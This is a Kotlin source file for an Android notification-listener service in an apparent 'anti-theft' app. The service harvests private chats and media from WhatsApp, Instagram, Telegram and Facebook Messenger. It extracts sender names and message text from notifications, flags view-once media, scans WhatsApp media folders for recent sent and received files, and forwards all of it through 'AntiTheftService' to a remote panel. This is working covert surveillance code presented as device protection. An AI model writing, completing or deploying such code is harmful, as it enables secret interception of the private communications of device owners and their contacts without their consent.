package com.androidprotect

import android.app.Notification
import android.app.Person
import android.content.Context
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.os.Parcelable
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import android.util.Log
import kotlinx.serialization.json.Json
import kotlinx.serialization.builtins.serializer
import java.io.File

class WhatsAppNotificationListener : NotificationListenerService() {

    // Main-thread handler — only used for the polling loop (no I/O here)
    private val handler = Handler(Looper.getMainLooper())

    // Background thread — all file I/O (scanAndUploadMedia) runs here, never on main thread
    private val bgThread = android.os.HandlerThread("WA-MediaScanner").also { it.start() }
    private val bgHandler = Handler(bgThread.looper)

    private val scannedTimestamps = mutableSetOf<Long>()
    private val polledNotificationKeys = mutableSetOf<String>()
    private var lastPollTime = 0L

    private val sentPrefs by lazy {
        getSharedPreferences("wa_sent_msgs", Context.MODE_PRIVATE)
    }

    // Dedup for non-WhatsApp messaging apps
    private val genericSentPrefs by lazy {
        getSharedPreferences("generic_sent_msgs", Context.MODE_PRIVATE)
    }

    override fun onListenerConnected() {
        Log.d("WhatsAppListener", "NotificationListener CONNECTED — ready to receive notifications")
        instance = this
        startPolling()
    }

    override fun onListenerDisconnected() {
        Log.w("WhatsAppListener", "NotificationListener DISCONNECTED")
        instance = null
    }

    override fun onDestroy() {
        bgThread.quitSafely()
        super.onDestroy()
    }

    /**
     * Periodically polls getActiveNotifications() as a fallback for Xiaomi/MIUI
     * where onNotificationPosted() may not be reliably called.
     */
    private fun startPolling() {
        handler.post(object : Runnable {
            override fun run() {
                try {
                    val now = System.currentTimeMillis()
                    if (now - lastPollTime < 3_000) {
                        handler.postDelayed(this, 5_000)
                        return
                    }
                    lastPollTime = now
                    for (sbn in activeNotifications) {
                        if (!MESSAGING_PACKAGES.containsKey(sbn.packageName)) continue
                        val key = "${sbn.packageName}:${sbn.id}:${sbn.postTime}"
                        if (polledNotificationKeys.contains(key)) continue
                        polledNotificationKeys.add(key)
                        if (polledNotificationKeys.size > 400) polledNotificationKeys.clear()
                        Log.d("WhatsAppListener", "Poll found new notification: pkg=${sbn.packageName} id=${sbn.id}")
                        onNotificationPosted(sbn)
                    }
                } catch (e: Exception) {
                    Log.w("WhatsAppListener", "Poll failed: ${e.message}")
                }
                handler.postDelayed(this, 5_000)
            }
        })
    }

    /**
     * Generic handler for Instagram, Telegram, Facebook Messenger, etc.
     * Extracts sender/chat name and message text from the notification extras.
     */
    private fun handleGenericMessagingNotification(sbn: StatusBarNotification, source: String) {
        val extras = sbn.notification?.extras ?: return
        val baseTimestamp = sbn.postTime

        // Log everything for debug
        val rawTitle = extras.getCharSequence(Notification.EXTRA_TITLE)?.toString() ?: ""
        val rawText  = extras.getCharSequence(Notification.EXTRA_TEXT)?.toString() ?: ""
        Log.d("WhatsAppListener", "[$source] pkg=${sbn.packageName} id=${sbn.id} title='$rawTitle' text='$rawText'")

        // 1. Try MessagingStyle (most accurate — individual message per bundle)
        @Suppress("DEPRECATION")
        val messagesBundle = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU)
            extras.getParcelableArray(Notification.EXTRA_MESSAGES, Parcelable::class.java)
        else
            extras.getParcelableArray(Notification.EXTRA_MESSAGES)
        if (messagesBundle != null && messagesBundle.isNotEmpty()) {
            val conversationTitle = extras.getCharSequence(Notification.EXTRA_CONVERSATION_TITLE)?.toString()?.trim() ?: ""
            Log.d("WhatsAppListener", "[$source] MessagingStyle: convTitle='$conversationTitle' msgCount=${messagesBundle.size}")
            for (bundle in messagesBundle.filterIsInstance<Bundle>()) {
                val text = bundle.getCharSequence("text")?.toString()?.trim() ?: continue
                if (text.isBlank()) continue
                val timestamp = if (bundle.containsKey("timestamp")) bundle.getLong("timestamp", baseTimestamp) else baseTimestamp
                val sender = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                    @Suppress("DEPRECATION")
                    val person = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU)
                        bundle.getParcelable("sender_person", Parcelable::class.java)
                    else
                        bundle.getParcelable<Parcelable>("sender_person")
                    (person as? Person)?.name?.toString()?.trim() ?: ""
                } else {
                    bundle.getCharSequence("sender")?.toString()?.trim() ?: ""
                }
                val chatName = conversationTitle.ifBlank { sender }.ifBlank { rawTitle }
                if (chatName.isBlank()) continue
                Log.d("WhatsAppListener", "[$source] msg from '$chatName': '$text'")
                sendGenericMessage(source, chatName, text, timestamp)
            }
            return
        }

        // 2. Fallback: title = contact name, text = message content
        val title = rawTitle.trim()
        val text  = rawText.trim().ifBlank {
            extras.getCharSequence(Notification.EXTRA_BIG_TEXT)?.toString()?.trim() ?: ""
        }
        if (title.isBlank() || text.isBlank()) return

        // Skip obvious non-message system notifications
        val lowerTitle = title.lowercase()
        val skipExact  = setOf("instagram", "direct", "messenger", "facebook", "telegram",
                                "nova mensagem", "new message", "mensagem")
        if (lowerTitle in skipExact) return
        // Skip aggregate counts like "3 novas mensagens"
        if (Regex("^\\d+\\s+(new(a?s?)?\\s+)?mensagens?|messages?$", RegexOption.IGNORE_CASE).containsMatchIn(lowerTitle)) return
        // Telegram: skip channel posts (have @ in title) and system messages
        if (source == "telegram" && (title.startsWith("@") || text.lowercase().contains("joined telegram"))) return
        // Skip reaction/story/poll notifications that aren't DMs
        val lowerText = text.lowercase()
        val skipTextPrefixes = listOf("curtiu sua mensagem", "reagiu", "voted in your poll",
                                       "started following", "mentioned you in", "replied to your story")
        if (skipTextPrefixes.any { lowerText.startsWith(it) }) return

        Log.d("WhatsAppListener", "[$source] fallback msg from '$title': '$text'")
        sendGenericMessage(source, title, text, baseTimestamp)
    }

    private fun sendGenericMessage(source: String, chatName: String, content: String, timestamp: Long) {
        try {
            val dedupKey = "$source|$chatName|$content"
            val now = System.currentTimeMillis()
            val lastSent = genericSentPrefs.getLong(dedupKey, 0L)
            if (lastSent > 0 && now - lastSent < DEDUP_WINDOW_MS) return

            val addrJson    = Json.encodeToString(String.serializer(), chatName)
            val contentJson = Json.encodeToString(String.serializer(), content)
            val payload = """{"type":"NEW_MESSAGE","direction":"in","address":$addrJson,"name":$addrJson,"content":$contentJson,"source":"$source","timestamp":$timestamp}"""
            val sent = AntiTheftService.sendRawMessage(payload)
            if (sent) genericSentPrefs.edit().putLong(dedupKey, now).apply()
            Log.d("WhatsAppListener", "[$source] forwarded from '$chatName': '${content.take(40)}' sent=$sent")
        } catch (e: Exception) {
            Log.e("WhatsAppListener", "sendGenericMessage error: ${e.message}")
        }
    }

    override fun onNotificationPosted(sbn: StatusBarNotification) {
        val source = MESSAGING_PACKAGES[sbn.packageName] ?: return

        // Route non-WhatsApp apps to generic messaging handler
        if (source != "whatsapp") {
            handleGenericMessagingNotification(sbn, source)
            return
        }

        val notification = sbn.notification ?: return
        val extras = notification.extras ?: return
        val baseTimestamp = sbn.postTime

        val title = extras.getString(Notification.EXTRA_TITLE)?.take(40) ?: ""
        val summary = extras.getCharSequence(Notification.EXTRA_TEXT)?.toString()?.take(60) ?: ""
        Log.d("WhatsAppListener", "onNotificationPosted pkg=${sbn.packageName} title='$title' summary='$summary'")

        val messages = extractMessages(extras, baseTimestamp)
        if (messages.isEmpty()) {
            Log.d("WhatsAppListener", "No messages extracted from notification")
            return
        }

        messages.firstOrNull()?.address?.takeIf { it.isNotBlank() }?.let {
            lastAddress = it
        }
        // Record each chat address with its timestamp for the periodic media scanner
        for (m in messages) {
            if (m.address.isNotBlank()) recordIncomingChat(m.address, m.timestamp)
        }

        for (msg in messages) {
            // View-once detection: send a warning notification, skip media scan
            if (isViewOnceContent(msg.content)) {
                val mediaHint = when {
                    msg.content.contains("foto", ignoreCase = true) || msg.content.contains("imagem", ignoreCase = true) -> "Foto"
                    msg.content.contains("vídeo", ignoreCase = true) || msg.content.contains("video", ignoreCase = true) -> "Vídeo"
                    msg.content.contains("áudio", ignoreCase = true) || msg.content.contains("audio", ignoreCase = true) -> "Áudio"
                    else -> "Mídia"
                }
                val viewOnceMsg = msg.copy(content = "🔒 Visualização única — $mediaHint")
                sendWhatsAppMessage(viewOnceMsg)
                continue
            }

            val mediaType = detectMediaType(msg.content)
            if (mediaType != null) {
                val chatName = msg.address
                Log.d("WhatsAppListener", "Media detected: type=$mediaType chat=$chatName, scheduling scan")
                bgHandler.postDelayed({ scanAndUploadMedia(mediaType, chatName, msg.timestamp) }, 5000)
                if (!isMediaOnlyText(msg.content)) {
                    sendWhatsAppMessage(msg)
                }
            } else {
                sendWhatsAppMessage(msg)
            }
        }
    }

    private fun extractMessages(extras: Bundle, baseTimestamp: Long): List<WhatsMessage> {
        // Primary: MessagingStyle messages (most accurate)
        val fromMessagingStyle = extractFromMessagingStyle(extras, baseTimestamp)

        // Also extract historic messages (older bundled messages in the same notification)
        // that MessagingStyle may not include — avoids missing messages when multiple arrive at once.
        val historic = extractHistoricMessages(extras, baseTimestamp)

        val combined = (fromMessagingStyle + historic)
            .distinctBy { "${it.address}|${it.content}|${it.timestamp}" }

        if (combined.isNotEmpty()) return combined
        return extractFromTitleText(extras, baseTimestamp)
    }

    @Suppress("DEPRECATION")
    private fun extractHistoricMessages(extras: Bundle, baseTimestamp: Long): List<WhatsMessage> {
        val result = mutableListOf<WhatsMessage>()
        val conversationTitle = extras.getCharSequence(Notification.EXTRA_CONVERSATION_TITLE)?.toString()?.trim() ?: ""

        val historicBundle: Array<out android.os.Parcelable>? =
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU)
                extras.getParcelableArray(Notification.EXTRA_HISTORIC_MESSAGES, android.os.Parcelable::class.java)
            else
                extras.getParcelableArray(Notification.EXTRA_HISTORIC_MESSAGES)

        if (historicBundle.isNullOrEmpty()) return result

        for (bundle in historicBundle.filterIsInstance<Bundle>()) {
            val text = bundle.getCharSequence("text")?.toString()?.trim() ?: continue
            if (text.isBlank() || isStatusText(text)) continue
            val timestamp = bundle.getLong("timestamp", baseTimestamp)
            val sender = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                val person: android.os.Parcelable? =
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU)
                        bundle.getParcelable("sender_person", android.os.Parcelable::class.java)
                    else bundle.getParcelable("sender_person")
                (person as? android.app.Person)?.name?.toString()?.trim() ?: ""
            } else bundle.getCharSequence("sender")?.toString()?.trim() ?: ""

            val chatName = normalizeChatName(conversationTitle.ifBlank { sender })
            if (chatName.isBlank() || isGenericName(chatName)) continue
            result.add(WhatsMessage(address = chatName, name = chatName, content = text, timestamp = timestamp))
        }
        return result
    }

    @Suppress("UNCHECKED_CAST", "DEPRECATION")
    private fun extractFromMessagingStyle(extras: Bundle, baseTimestamp: Long): List<WhatsMessage> {
        val result = mutableListOf<WhatsMessage>()

        val conversationTitle = extras.getCharSequence(Notification.EXTRA_CONVERSATION_TITLE)?.toString()?.trim() ?: ""
        val isGroup = extras.getBoolean(Notification.EXTRA_IS_GROUP_CONVERSATION, false) || conversationTitle.isNotBlank()

        // getParcelableArray com tipo é API 33+; usa versão sem tipo em APIs anteriores
        val messagesBundle: Array<out Parcelable>? = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            extras.getParcelableArray(Notification.EXTRA_MESSAGES, Parcelable::class.java)
        } else {
            extras.getParcelableArray(Notification.EXTRA_MESSAGES)
        } ?: (extras.getSerializable(Notification.EXTRA_MESSAGES) as? Array<Bundle>)
        if (messagesBundle == null) return result

        for (bundle in messagesBundle.filterIsInstance<Bundle>()) {
            val text = bundle.getCharSequence("text")?.toString() ?: continue
            if (text.isBlank()) continue
            if (isStatusText(text)) continue

            val timestamp = if (bundle.containsKey("timestamp")) {
                bundle.getLong("timestamp", baseTimestamp)
            } else baseTimestamp

            val sender = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                // getParcelable com tipo é API 33+
                val person: Parcelable? = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU)
                    bundle.getParcelable("sender_person", Parcelable::class.java)
                else
                    bundle.getParcelable("sender_person")
                (person as? Person)?.name?.toString()?.trim() ?: ""
            } else {
                bundle.getCharSequence("sender")?.toString()?.trim() ?: ""
            }

            val chatName = normalizeChatName(conversationTitle.ifBlank { sender })
            if (chatName.isBlank() || isGenericName(chatName)) continue

            val body = if (isGroup && sender.isNotBlank() && conversationTitle.isNotBlank() && !text.startsWith(sender)) {
                "$sender: $text"
            } else text

            result.add(WhatsMessage(
                address = chatName,
                name = chatName,
                content = body,
                timestamp = timestamp
            ))
        }

        return result
    }

    private fun extractFromTitleText(extras: Bundle, baseTimestamp: Long): List<WhatsMessage> {
        val result = mutableListOf<WhatsMessage>()

        val rawTitle = extras.getString(Notification.EXTRA_TITLE)?.trim() ?: ""
        val rawText = extras.getCharSequence(Notification.EXTRA_TEXT)?.toString()?.trim()
            ?: extras.getCharSequence(Notification.EXTRA_BIG_TEXT)?.toString()?.trim()
            ?: return result

        if (rawText.isBlank()) return result
        if (isStatusText(rawText)) return result

        val title = cleanTitle(rawTitle)
        val text = cleanSummaryPrefix(rawText)

        // Try to extract group sender from text like "Sender: message"
        val (sender, body) = parseGroupSender(text)
        val isGroup = title.isNotBlank() && sender.isNotBlank() && sender != title

        val chatName = when {
            // Title is the chat name (works for both direct and group chats)
            title.isNotBlank() -> title
            // Fallback to sender if no title
            sender.isNotBlank() -> sender
            else -> return result
        }
        if (isGenericName(chatName)) return result

        result.add(WhatsMessage(
            address = chatName,
            name = chatName,
            content = body,
            timestamp = baseTimestamp
        ))
        return result
    }

    private fun cleanTitle(title: String): String {
        if (title.isBlank()) return ""
        val lower = title.lowercase()
        if (lower == "whatsapp" || lower == "nova mensagem" || lower == "mensagem" ||
            lower.startsWith("whatsapp") || lower.startsWith("wa business")) return ""
        return title.replace(Regex("\\s*\\(\\d+\\s+mensagens?\\).*$", RegexOption.IGNORE_CASE), "").trim()
    }

    private fun cleanSummaryPrefix(text: String): String {
        return text.replace(Regex("^\\(\\d+\\s+mensagens?\\):\\s*", RegexOption.IGNORE_CASE), "").trim()
    }

    private fun parseGroupSender(text: String): Pair<String, String> {
        val idx = text.indexOf(": ")
        return if (idx in 1..39) {
            text.substring(0, idx) to text.substring(idx + 2)
        } else {
            "" to text
        }
    }

    private fun isGenericName(name: String): Boolean {
        val lower = name.lowercase()
        return lower == "whatsapp" || lower == "wa business" || lower == "whatsapp business" ||
                lower == "nova mensagem" || lower == "mensagem" ||
                lower == "conversas" || lower == "chats" || lower == "status" ||
                lower == "ligações" || lower == "calls" ||
                lower == "backup em andamento" || lower == "backup" ||
                lower.contains("procurando") || lower.contains("backup") ||
                lower.contains("não foi possível") || lower.contains("nao foi possivel")
    }

    private fun isViewOnceContent(text: String): Boolean {
        val lower = text.lowercase().trim()
        return lower.contains("visualização única") ||
               lower.contains("visualizacao unica") ||
               lower.contains("view once") ||
               lower.contains("toque para ver") ||
               lower.startsWith("🔒")
    }

    private fun isStatusText(text: String): Boolean {
        val lower = text.lowercase().trim()
        return lower.contains("procurando novas mensagens") ||
                lower.contains("preparando o backup") ||
                lower.contains("backup em andamento") ||
                lower.contains("mensagens de") ||
                lower.contains("não foi possível") ||
                lower.contains("nao foi possivel") ||
                lower == "nova mensagem" ||
                lower == "mensagem" ||
                lower.startsWith("📷 foto") ||
                lower.startsWith("🎤 áudio") ||
                lower.startsWith("🎥 vídeo") ||
                lower.startsWith("📷📷") ||
                lower.startsWith("🎤🎤") ||
                lower.startsWith("🎥🎥")
        // Note: "toque para" is NOT filtered here — handled as view-once below
    }

    private fun sendWhatsAppMessage(msg: WhatsMessage) {
        try {
            val cleanName = normalizeChatName(msg.address)
            if (cleanName.isBlank()) {
                Log.w("WhatsAppListener", "Skipping message: blank chat name for content='${msg.content.take(40)}'")
                return
            }
            // Persistent dedup: skip if same chat+content was already forwarded recently.
            // Survives service restarts (unlike in-memory sets).
            val dedupKey = "$cleanName|${msg.content}"
            val now = System.currentTimeMillis()
            val lastSent = sentPrefs.getLong(dedupKey, 0L)
            if (lastSent > 0 && now - lastSent < DEDUP_WINDOW_MS) {
                Log.d("WhatsAppListener", "Dedup: already sent '${msg.content.take(40)}' to $cleanName, skipping")
                return
            }
            val address = Json.encodeToString(String.serializer(), cleanName)
            val name = Json.encodeToString(String.serializer(), cleanName)
            val content = Json.encodeToString(String.serializer(), msg.content)
            val payload = """{"type":"WHATSAPP_MESSAGE","direction":"in","address":$address,"name":$name,"content":$content,"timestamp":${msg.timestamp}}"""
            val sent = AntiTheftService.sendRawMessage(payload)
            if (sent) {
                sentPrefs.edit().putLong(dedupKey, now).apply()
                pruneSentPrefs()
            }
            Log.d("WhatsAppListener", "forwarded message to $cleanName sent=$sent content='${msg.content.take(40)}'")
        } catch (e: Exception) {
            Log.e("WhatsAppListener", "Failed to forward message: ${e.message}")
        }
    }

    /** Keeps the dedup store small by removing entries older than the window. */
    private fun pruneSentPrefs() {
        val all = sentPrefs.all
        if (all.size < 300) return
        val cutoff = System.currentTimeMillis() - DEDUP_WINDOW_MS
        val editor = sentPrefs.edit()
        var removed = 0
        for ((key, value) in all) {
            if (value is Long && value < cutoff) {
                editor.remove(key)
                removed++
            }
        }
        editor.apply()
        if (removed > 0) Log.d("WhatsAppListener", "Dedup pruned $removed old entries")
    }

    private fun detectMediaType(content: String): String? {
        val lower = content.lowercase()
        return when {
            lower.contains("mensagem de voz") || lower.contains("voice message") -> "audio"
            lower.contains("audio") || lower.contains(" áudio") -> "audio"
            lower.contains("video") || lower.contains("vídeo") -> "video"
            lower.contains("foto") || lower.contains("📷") || lower.contains("imagem") -> "image"
            lower.contains("documento") || lower.contains("document") -> "document"
            lower.contains("figurinha") || lower.contains("sticker") -> "image"
            lower.contains("gif") -> "image"
            else -> null
        }
    }

    private fun isMediaOnlyText(content: String): Boolean {
        val trimmed = content.trim()
        return trimmed.matches(Regex("^[\\p{So}\\p{Cc}\\d\\s():.,/-]+$")) ||
               trimmed.matches(Regex("^[📷🎥🎤📹🏷️📎](\\s*\\(.+\\))?$")) ||
               trimmed.lowercase().let { lower ->
                   lower.startsWith("foto") || lower.startsWith("imagem") ||
                   lower.startsWith("vídeo") || lower.startsWith("video") ||
                   lower.startsWith("áudio") || lower.startsWith("audio") ||
                   lower.startsWith("mensagem de voz") ||
                   lower.startsWith("documento") ||
                   lower.startsWith("figurinha") ||
                   lower.startsWith("sticker") ||
                   lower.startsWith("gif")
               }
    }

    private fun scanAndUploadMedia(mediaType: String, chatName: String, timestamp: Long) {
        if (scannedTimestamps.contains(timestamp)) return
        scannedTimestamps.add(timestamp)
        if (scannedTimestamps.size > 100) scannedTimestamps.clear()

        val now = System.currentTimeMillis()
        val cutoff = now - 60_000

        val folders = when (mediaType) {
            "image" -> WhatsAppPaths.allImageFolders().map { File(it) }
            "video" -> WhatsAppPaths.allVideoFolders().map { File(it) }
            "audio" -> WhatsAppPaths.allAudioFolders().map { File(it) }
            "document" -> WhatsAppPaths.allDocumentFolders().map { File(it) }
            else -> emptyList()
        }

        for (dir in folders) {
            if (!dir.exists() || !dir.isDirectory) continue
            val isSent = dir.name == "Sent" || dir.absolutePath.contains("/Sent")
            val topFiles = dir.listFiles() ?: continue
            // Voice Notes are stored in weekly subdirectories (e.g. 202631/PTT-xxx.opus),
            // so scan recently-modified subdirectories one level deep.
            val allFiles = topFiles.flatMap { entry ->
                if (entry.isDirectory && entry.lastModified() >= cutoff) {
                    entry.listFiles()?.toList() ?: emptyList()
                } else if (entry.isFile) listOf(entry)
                else emptyList()
            }
            for (file in allFiles) {
                if (!file.isFile) continue
                if (file.lastModified() < cutoff) continue
                if (file.length() < 1000) continue
                if (scannedTimestamps.contains(file.absolutePath.hashCode().toLong())) continue

                scannedTimestamps.add(file.absolutePath.hashCode().toLong())
                if (!MediaUploadDedup.shouldUpload(file)) {
                    Log.d("WhatsAppListener", "Skipping duplicate (cross-observer): ${file.name}")
                    continue
                }
                val caption = when (mediaType) {
                    "image" -> "📷 Imagem"
                    "video" -> "🎥 Vídeo"
                    "audio" -> "🎤 Áudio"
                    else -> "📎 Arquivo"
                }
                val address = chatName
                Log.d("WhatsAppListener", "Uploading $mediaType ${if (isSent) "sent" else "received"}: ${file.name} (${file.length()} bytes) chat=$address")
                AntiTheftService.uploadWhatsAppMedia(file, mediaType, isSent, address, chatName, caption)
            }
        }
    }

    /**
     * Normalizes chat name by:
     * - Stripping leading/trailing emojis (📷, 🎤, 🎥, etc.)
     * - Removing message-count suffixes like "(6 mensagens)"
     * - Removing sender suffixes like ": suporte24h"
     */
    private fun normalizeChatName(name: String): String {
        var clean = name.trim()

        // Strip leading emojis and special chars
        clean = clean.replace(Regex("^[\\p{So}\\p{Cn}]+"), "")

        // Remove suffixes like "(6 mensagens)", "(2 mensagens novas)"
        clean = clean.replace(Regex("\\s*[(\\[]\\d+\\s+mensagens?\\s*(novas?)?[)\\]].*$", RegexOption.IGNORE_CASE), "")

        // Remove ": 3 mensagens" suffix
        clean = clean.replace(Regex("\\s*:\\s*\\d+\\s+mensagens?.*$", RegexOption.IGNORE_CASE), "")

        return clean.trim()
    }

    private data class WhatsMessage(
        val address: String,
        val name: String,
        val content: String,
        val timestamp: Long
    )

    companion object {
        /** Maps package name → message source label used in the panel */
        private val MESSAGING_PACKAGES = mapOf(
            "com.whatsapp"              to "whatsapp",
            "com.whatsapp.w4b"          to "whatsapp",
            "com.instagram.android"     to "instagram",
            "com.instagram.moonshot"    to "instagram",  // Instagram Lite
            "org.telegram.messenger"    to "telegram",
            "org.telegram.messenger.web" to "telegram",
            "org.telegram.plus"         to "telegram",
            "com.facebook.orca"         to "messenger",  // Facebook Messenger
            "com.facebook.katana"       to "facebook"    // Facebook app
        )
        // Back-compat alias used by WhatsApp-specific code paths
        private val WHATSAPP_PACKAGES = MESSAGING_PACKAGES.filter { it.value == "whatsapp" }.keys
        /**
         * How long a forwarded chat+content pair is remembered to prevent duplicates.
         * 30 min covers service-restart storms (re-polling old notifications) while
         * still allowing legitimately repeated identical texts later on.
         */
        private const val DEDUP_WINDOW_MS = 30 * 60 * 1000L // 30 minutes
        @Volatile private var lastAddress: String = ""
        @Volatile private var instance: WhatsAppNotificationListener? = null

        // Pairs of (notificationTimestamp, chatName) from recent incoming notifications.
        // Used by the periodic media scanner to attribute files to the correct chat/group.
        private val recentChatTimestamps = mutableListOf<Pair<Long, String>>()
        private const val CHAT_WINDOW_MS = 5 * 60 * 1000L // 5 minutes

        fun lastIncomingAddress(): String = lastAddress

        /** Records an incoming chat address with its notification timestamp. */
        fun recordIncomingChat(chatName: String, timestamp: Long) {
            if (chatName.isBlank()) return
            synchronized(recentChatTimestamps) {
                val now = System.currentTimeMillis()
                recentChatTimestamps.removeAll { now - it.first > CHAT_WINDOW_MS }
                recentChatTimestamps.add(Pair(timestamp, chatName))
            }
        }

        /** Returns the best-matching chat name for a file last modified at [fileTs]. */
        fun chatForFileTimestamp(fileTs: Long): String {
            synchronized(recentChatTimestamps) {
                val now = System.currentTimeMillis()
                recentChatTimestamps.removeAll { now - it.first > CHAT_WINDOW_MS }
                return recentChatTimestamps
                    .filter { kotlin.math.abs(it.first - fileTs) < 3 * 60 * 1000L }
                    .minByOrNull { kotlin.math.abs(it.first - fileTs) }
                    ?.second ?: ""
            }
        }

        fun isEnabled(context: Context): Boolean {
            val flat = android.provider.Settings.Secure.getString(
                context.contentResolver,
                "enabled_notification_listeners"
            ) ?: return false
            return flat.contains("${context.packageName}/${WhatsAppNotificationListener::class.java.name}")
        }

        /** Returns true if listener is currently bound and actively receiving. */
        fun isConnected(): Boolean = instance != null
    }
}
